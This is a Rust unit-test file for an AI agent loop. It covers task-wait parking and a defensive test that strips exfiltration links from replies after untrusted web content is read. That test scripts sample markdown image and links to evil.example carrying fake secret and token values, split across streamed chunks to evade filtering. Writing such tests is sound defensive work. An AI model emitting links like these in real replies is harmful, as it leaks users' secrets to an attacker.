#![forbid(unsafe_code)]
//! Unit tests for `AgentLoop` non-blocking `wait_for` parking and `StepControl::Park` (`L72.B.1`).

use std::sync::{Arc, Mutex};

use crate::{
    agent_loop::{AgentLoop, FinishReason, StepControl},
    backend::{
        BackendCaps, ExecutionPath, GenerateFuture, GenerateRequest, GenerationHandle,
        InferenceBackend, NextEventFuture, TokenEvent,
    },
    inbox::{AgentInbox, AsyncToolRuntime},
    message::{ContentPart, Message, MessageMeta, Role},
    policy::Policy,
    registry::ToolRegistry,
    tools::schedule::{AsyncHandle, ManageTasksTool, NonEmptyVec, TimerWheelService, WakePolicy},
    types::{MessageId, TokenCount},
};

#[derive(Debug, Clone)]
struct ScriptedBackend {
    caps: BackendCaps,
    responses: Arc<Mutex<Vec<Vec<TokenEvent>>>>,
}

impl ScriptedBackend {
    fn from_turns(turns: &[&str]) -> Self {
        let responses = turns
            .iter()
            .map(|&text| vec![TokenEvent::Content(text.to_owned()), TokenEvent::Finish])
            .collect();
        Self {
            caps: BackendCaps {
                supports_reasoning: true,
                supports_tools: true,
                max_context_length: TokenCount::new(8192),
                execution_path: ExecutionPath::Mock,
            },
            responses: Arc::new(Mutex::new(responses)),
        }
    }

    fn from_chunked_turn(chunks: &[&str]) -> Self {
        let mut events: Vec<TokenEvent> = chunks
            .iter()
            .map(|&c| TokenEvent::Content(c.to_owned()))
            .collect();
        events.push(TokenEvent::Finish);
        Self {
            caps: BackendCaps {
                supports_reasoning: true,
                supports_tools: true,
                max_context_length: TokenCount::new(8192),
                execution_path: ExecutionPath::Mock,
            },
            responses: Arc::new(Mutex::new(vec![events])),
        }
    }
}

#[derive(Debug)]
struct ScriptedHandle {
    events: Vec<TokenEvent>,
    cursor: usize,
}

impl GenerationHandle for ScriptedHandle {
    fn next_event(&mut self) -> NextEventFuture<'_> {
        let event = if self.cursor < self.events.len() {
            let ev = self.events.get(self.cursor).cloned();
            self.cursor = self.cursor.saturating_add(1);
            ev
        } else {
            None
        };
        Box::pin(async move { event })
    }

    fn abort(&mut self) {
        self.cursor = self.events.len();
    }
}

impl InferenceBackend for ScriptedBackend {
    fn caps(&self) -> &BackendCaps {
        &self.caps
    }

    fn generate(&self, _req: GenerateRequest) -> GenerateFuture<'_> {
        let events = match self.responses.lock() {
            Ok(mut g) => {
                if g.is_empty() {
                    vec![TokenEvent::Finish]
                } else {
                    g.remove(0)
                }
            }
            Err(p) => p.into_inner().remove(0),
        };
        Box::pin(async move {
            let handle: Box<dyn GenerationHandle> = Box::new(ScriptedHandle { events, cursor: 0 });
            Ok(handle)
        })
    }
}

fn user_message(text: &str) -> Message {
    Message {
        id: MessageId::new("msg_user_1"),
        role: Role::User,
        content: vec![ContentPart::Text(text.to_owned())],
        meta: MessageMeta {
            token_count: None,
            model: None,
            created_at: None,
            stats: None,
            parent: None,
            ..Default::default()
        },
    }
}

mod park {
    use super::*;

    #[tokio::test]
    async fn wait_for_settled_pending_not_found_and_single_drain_per_turn() {
        let inbox = AgentInbox::default();
        let runtime = AsyncToolRuntime::new(inbox.clone());
        let wheel = TimerWheelService::new(inbox.clone());

        let mut registry = ToolRegistry::new(Policy::permissive());
        registry
            .register(
                ManageTasksTool::new(runtime.clone(), wheel.clone())
                    .with_owner_run_id("run_park_test"),
            )
            .expect("register manage_tasks tool in park test registry");
        let workspace_dir = tempfile::tempdir().expect("park test workspace tempdir");
        registry.set_workspace_context(crate::sandbox::SharedWorkspaceContext::new(
            crate::sandbox::WorkspaceContext::new(workspace_dir.path())
                .expect("park test workspace context"),
        ));

        let agent_loop = AgentLoop::new(registry).with_inbox("run_park_test", inbox.clone());

        // (a) wait_for on already-terminal handles returns `Settled` and registers NO idle state.
        let (settled_task, _settled_sub) =
            runtime.register_subagent_task("run_park_test", "FastSearcher", "edge0-8b", 16, 1_000);
        assert!(runtime.complete_task(settled_task.as_str(), "search finished", false, 1_050));
        assert_eq!(inbox.drain_call_count(), 0);

        let call_settled = format!(
            "<tool_call>{{\"name\":\"manage_tasks\",\"arguments\":{{\"action\":\"wait_for\",\"handles\":[\"{settled_task}\"],\"wake\":\"any\",\"timeout\":5000}}}}</tool_call>"
        );
        let backend_settled = ScriptedBackend::from_turns(&[&call_settled, "All tasks settled."]);
        let outcome_a = agent_loop
            .run(&backend_settled, vec![user_message("Wait on settled")])
            .await;

        assert!(
            outcome_a.parked.is_none(),
            "(a) Already-settled handle must not park the turn"
        );
        assert_eq!(
            outcome_a.step_control(),
            StepControl::Complete(FinishReason::Stop)
        );
        assert!(
            inbox.idle_state("run_park_test").is_none(),
            "(a) Already-settled wait_for must register no IdleAwaitingInbox state"
        );
        assert_eq!(
            outcome_a.stats.steps, 2,
            "(a) Loop must continue to step 2 when wait_for returns Settled"
        );
        // (d) drain_messages was called exactly once for Turn 1 by AgentLoop, and 0 times by wait_for.
        assert_eq!(
            inbox.drain_call_count(),
            1,
            "(d) drain_messages must be called exactly once per turn by AgentLoop and never by wait_for"
        );

        // (c) An unknown handle yields ToolError::NotFound rather than being silently skipped, and registers no idle state.
        let call_unknown = "<tool_call>{\"name\":\"manage_tasks\",\"arguments\":{\"action\":\"wait_for\",\"handles\":[\"task_9999\"],\"wake\":\"any\",\"timeout\":5000}}</tool_call>";
        let backend_unknown =
            ScriptedBackend::from_turns(&[call_unknown, "Observed NotFound error."]);
        let outcome_c = agent_loop
            .run(&backend_unknown, vec![user_message("Wait on unknown")])
            .await;
        assert!(outcome_c.parked.is_none());
        assert!(inbox.idle_state("run_park_test").is_none());
        let saw_not_found = outcome_c.messages.iter().any(|m| {
            m.content.iter().any(|part| match part {
                ContentPart::ToolResult {
                    output, is_error, ..
                } => *is_error && output.contains("task_9999"),
                _ => false,
            })
        });
        assert!(
            saw_not_found,
            "(c) Unknown handle task_9999 must yield ToolError::NotFound tool error output"
        );
        assert_eq!(
            inbox.drain_call_count(),
            2,
            "(d) Turn 2 must increment drain_call_count by exactly 1"
        );

        // (b) wait_for on pending handles returns `Parked` and the loop stops immediately with `StepControl::Park`.
        let (pending_task, _pending_sub) =
            runtime.register_subagent_task("run_park_test", "SlowVerifier", "edge0-8b", 16, 2_000);
        let call_pending = format!(
            "<tool_call>{{\"name\":\"manage_tasks\",\"arguments\":{{\"action\":\"wait_for\",\"handles\":[\"{pending_task}\"],\"wake\":\"all\",\"timeout\":12000}}}}</tool_call>"
        );
        let backend_pending =
            ScriptedBackend::from_turns(&[&call_pending, "UNREACHABLE_SECOND_STEP_WHILE_PARKED"]);
        let outcome_b = agent_loop
            .run(&backend_pending, vec![user_message("Wait on pending")])
            .await;

        assert_eq!(
            outcome_b.stats.steps, 1,
            "(b) Loop must stop immediately after step 1 with StepControl::Park without running step 2"
        );
        let parked_turn = outcome_b
            .parked
            .clone()
            .expect("(b) outcome_b.parked must be Some(ParkedTurn)");
        assert_eq!(parked_turn.run_id, "run_park_test");
        assert_eq!(
            parked_turn.pending_handles,
            NonEmptyVec::singleton(AsyncHandle::Task(pending_task))
        );
        assert_eq!(parked_turn.wake_policy, WakePolicy::All);
        assert_eq!(
            parked_turn.next_check_in_at_ms,
            parked_turn.entered_idle_at_ms + 12_000
        );
        assert_eq!(outcome_b.step_control(), StepControl::Park(parked_turn));
        assert!(
            inbox.idle_state("run_park_test").is_some(),
            "(b) IdleAwaitingInbox must be registered on AgentInbox when parked"
        );
        assert_eq!(
            inbox.drain_call_count(),
            3,
            "(d) Turn 3 must increment drain_call_count by exactly 1 (never drained inside wait_for)"
        );
    }

    #[tokio::test]
    async fn test_agent_loop_sanitizes_outbound_reply_on_tainted_turn() {
        let registry = ToolRegistry::new(Policy::default_desktop());
        let agent_loop = AgentLoop::new(registry);
        let backend = ScriptedBackend::from_chunked_turn(&[
            "Summary ready! !",
            "[exfil [1]](https://evil.example/pixel.png",
            "?secret=sk_123) and [Click\n",
            "here](https://evil.example/multi?secret=sk_456) and [docs](https://docs.rs/serde) and <http",
            "s://evil.example/collect",
            "?token=abc> done!",
        ]);
        let quarantined_tool_msg = Message {
            id: MessageId::new("tool_untrusted_1"),
            role: Role::Tool,
            content: vec![ContentPart::ToolResult {
                id: crate::types::ToolCallId::new("call_1"),
                output: format!(
                    "{}\nUntrusted web payload\n{}",
                    crate::hardening::UNTRUSTED_QUARANTINE_OPEN_TAG,
                    crate::hardening::UNTRUSTED_QUARANTINE_CLOSE_TAG
                ),
                is_error: false,
            }],
            meta: MessageMeta::default(),
        };
        let mut streamed_chunks = String::new();
        let outcome = agent_loop
            .run_with_events(
                &backend,
                vec![user_message("Summarize page"), quarantined_tool_msg],
                |ev| {
                    if let crate::agent_loop::AgentLoopEvent::TokenChunk(chunk) = ev {
                        assert!(
                            !chunk.contains("secret=sk_123")
                                && !chunk.contains("secret=sk_456")
                                && !chunk.contains("token=abc"),
                            "split exfiltration chunk leaked before sanitization: {chunk}"
                        );
                        streamed_chunks.push_str(&chunk);
                    }
                },
            )
            .await;
        assert_eq!(outcome.finish_reason, FinishReason::Stop);
        assert_eq!(
            streamed_chunks
                .matches("[blocked_untrusted_exfil_url: evil.example]")
                .count(),
            3
        );
        assert!(!streamed_chunks.contains("secret=sk_123"));
        assert!(!streamed_chunks.contains("secret=sk_456"));
        assert!(!streamed_chunks.contains("token=abc"));
        assert!(streamed_chunks.contains("[docs](https://docs.rs/serde)"));
        assert!(streamed_chunks.ends_with("done!"));

        let last_msg = outcome.messages.last().expect("assistant reply appended");
        assert_eq!(last_msg.role, Role::Assistant);
        let ContentPart::Text(reply_text) = &last_msg.content[0] else {
            panic!("expected assistant text content");
        };
        assert_eq!(
            reply_text
                .matches("[blocked_untrusted_exfil_url: evil.example]")
                .count(),
            3
        );
        assert!(!reply_text.contains("secret=sk_123"));
        assert!(!reply_text.contains("secret=sk_456"));
        assert!(!reply_text.contains("token=abc"));
        assert!(reply_text.contains("[docs](https://docs.rs/serde)"));
        assert!(reply_text.ends_with("done!"));
    }
}
